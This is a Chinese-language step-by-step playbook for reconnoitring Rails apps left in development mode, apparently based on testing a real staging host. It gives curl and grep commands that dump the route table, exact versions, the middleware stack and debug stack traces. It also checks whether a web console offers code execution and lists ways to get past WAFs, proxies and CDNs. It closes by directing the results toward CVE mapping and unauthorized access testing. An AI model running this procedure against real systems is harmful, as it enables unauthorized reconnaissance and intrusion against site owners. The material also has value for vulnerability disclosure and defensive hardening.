# Rails development 模式对外暴露 — 复现手册

## 结论

Rails 应用以 **development** 环境对外服务时，框架自带以下端点**无需任何凭据**即可读取：

| 端点 | 泄露内容 |
|---|---|
| `GET /rails/info/routes` | 全量路由表（HTML `<table>`，四列 Helper / HTTP Verb / Path / Controller#Action） |
| `GET /rails/info/properties` | Ruby / Rails / Rack / Puma 精确版本、Environment、Application root、DB schema 版本、完整 Middleware 列表 |
| `GET /rails/info` | 上述 info 端点索引页 |
| 任意未匹配 / 异常请求 | `ActionDispatch::DebugExceptions` 详细异常页（Full/Framework Trace，逐帧 gem 名+版本+文件+行号） |

实测环境：Ruby 3.0.6p216 / Rails 6.0.6.1 / Rack 2.2.8 / Puma 6.4.2，Application root `/app`（容器化），staging 子域；生产同路径 404。

## 前置条件

- 目标 443 可达；
- 应用跑在 development 环境（`RAILS_ENV=development`），常见于 staging / test / dev / qa / preview 子域，或容器部署忘改环境变量；
- 无需 Cookie / Token / 账号 / 任何请求体。
- 本机若挂 TUN / fake-IP DNS / 全局代理，curl 必须 `--noproxy '*'`，证书异常加 `-k`。

## 第 1 步：三连探测（状态码即判据）

```bash
H=https://<STAGING_HOST>
for p in /rails/info/routes /rails/info/properties /rails/info ; do
  curl.exe -sk --noproxy '*' -o /dev/null -w "%{http_code} %{size_download} $p\n" "$H$p"
done
```

判读：
- `200` + 数万~数十万字节 → development 暴露成立（routes 页通常是 50–200KB HTML）；
- `404` → 该实例为 production，或路由已移除；转第 3 步看异常页是否仍输出堆栈；
- `/rails/info` 本身是索引页，可判断还挂了哪些 info 端点。

## 第 2 步：抓全量路由表与版本

```bash
curl.exe -sk --noproxy '*' "$H/rails/info/routes"     -o routes.html
curl.exe -sk --noproxy '*' "$H/rails/info/properties" -o properties.html

# 路由表：Helper | HTTP Verb | Path | Controller#Action
grep -oE '<td class="verb">[A-Z]+</td>|<td class="path">[^<]+</td>|<td class="controller">[^<]+#[^<]+</td>' routes.html | head -100

# 版本与中间件
grep -oE '(Ruby|Rails|Rack|Puma) version[^<]*<[^>]*>[^<]+' properties.html
grep -oE 'ActionDispatch::[A-Za-z:]+|Rack::[A-Za-z:]+|Sentry[A-Za-z:]*|[A-Za-z]+::[A-Za-z]+Authentication' properties.html | sort -u
```

实测回显示例（脱敏）：

```
Ruby version   3.0.6p216
Rails version  6.0.6.1
Rack version   2.2.8
Puma           6.4.2
Environment    development
Application root  /app
DB schema      20251120170001
Middleware: ActionDispatch::DebugExceptions, Sentry::Rails::CaptureExceptions,
            Rack::TwilioWebhookAuthentication, ...
```

路由表中值得重点关注的内网/内部端点模式：
`POST /logins`、`POST /anonymous-users`、`/internal/jobs/:job`、`/workers/user-sync`、
`/surveys/typeform`、`/rails/conductor/action_mailbox/inbound_emails` 等。
拿到这份表就等于拿到了后续未授权测试的完整目标清单。

## 第 3 步：详细异常页（DebugExceptions）

即使 info 端点返回 404，也值得一试——production 下 DebugExceptions 只给静态 500，development 下才输出堆栈。

```bash
# Accept: text/html 才会渲染 HTML debug 页（否则走 JSON 分支）
curl.exe -sk --noproxy '*' -H 'Accept: text/html' \
  "$H/rails/conductor/action_mailbox/inbound_emails" -o err.html -w '%{http_code} %{size_download}\n'

grep -oE '<title>[^<]+</title>|Application root[^<]*|Framework Trace|Full Trace' err.html | head
```

判据：`HTTP 500` + 页面含 `Framework Trace` / `Full Trace` / `Rails.root: /app` → 确认
development + DebugExceptions 打开。逐帧内容是 `gem 名 + 版本 + 文件路径 + 行号`，
可直接反推应用内部类名、模块划分与容器目录结构。

实测：173KB HTML debug 页，含 actionmailbox / activerecord 调用栈逐帧。

## 第 4 步：确认有没有 web-console（决定能否往 RCE 走）

`/rails/conductor` 与 `web-console` 是两件事：前者只是 Action Mailbox 的管理界面，
后者才提供页面内嵌 REPL。

```bash
grep -c 'web-console\|data-remote-path="console"' err.html
```

- `0` → web-console gem 未安装，异常页只泄露信息，**不要**再在页面里找 REPL；
- 非 0 → 才去看内嵌 console 是否真的可交互（那是另一个漏洞面，需单独验证）。

实测该目标 `web-console` 未安装，因此未取得代码执行面。

## 常见失败原因

| 现象 | 原因 / 对策 |
|---|---|
| `/rails/info/routes` 直接 404 | 目标是 production。换 staging/dev/test 子域，别在生产反复打 |
| `/rails/*` 401 / 403 / SPA 兜底 HTML | 反向代理或 WAF 拦了路径；试 `--path-as-is`、换 Host/SNI |
| 异常体是 JSON，无 HTML debug 页 | 请求没带 `Accept: text/html` |
| 404 被 CDN 缓存 | 加随机 query，或 `--resolve` 钉源站 IP（Host/SNI 保持原域名） |
| 200 但只有几十字节 | 可能是 SPA 兜底或自定义路由，不是真 info 页；看响应体结构再判 |

## 阴性对照（必做）

同路径打生产子域应返回 404，用来证明暴露是 staging/development 特有：

```
GET /rails/info/routes HTTP/1.1
Host: <PROD_HOST>
→ HTTP/1.1 404 {"errors":["Not Found"]}
```

## 产出怎么用

1. 路由表 → 内部端点清单（登录、匿名用户创建、任务队列、worker 同步、webhook、conductor）；
2. properties → 精确版本 + 中间件栈 → 映射已知 CVE 与攻击面；
3. debug 页 → 应用内部类名/目录结构，辅助后续参数与接口推测；
4. 再按具体端点做未授权 / 越权 / 鉴权绕过测试（本条只负责侦察面）。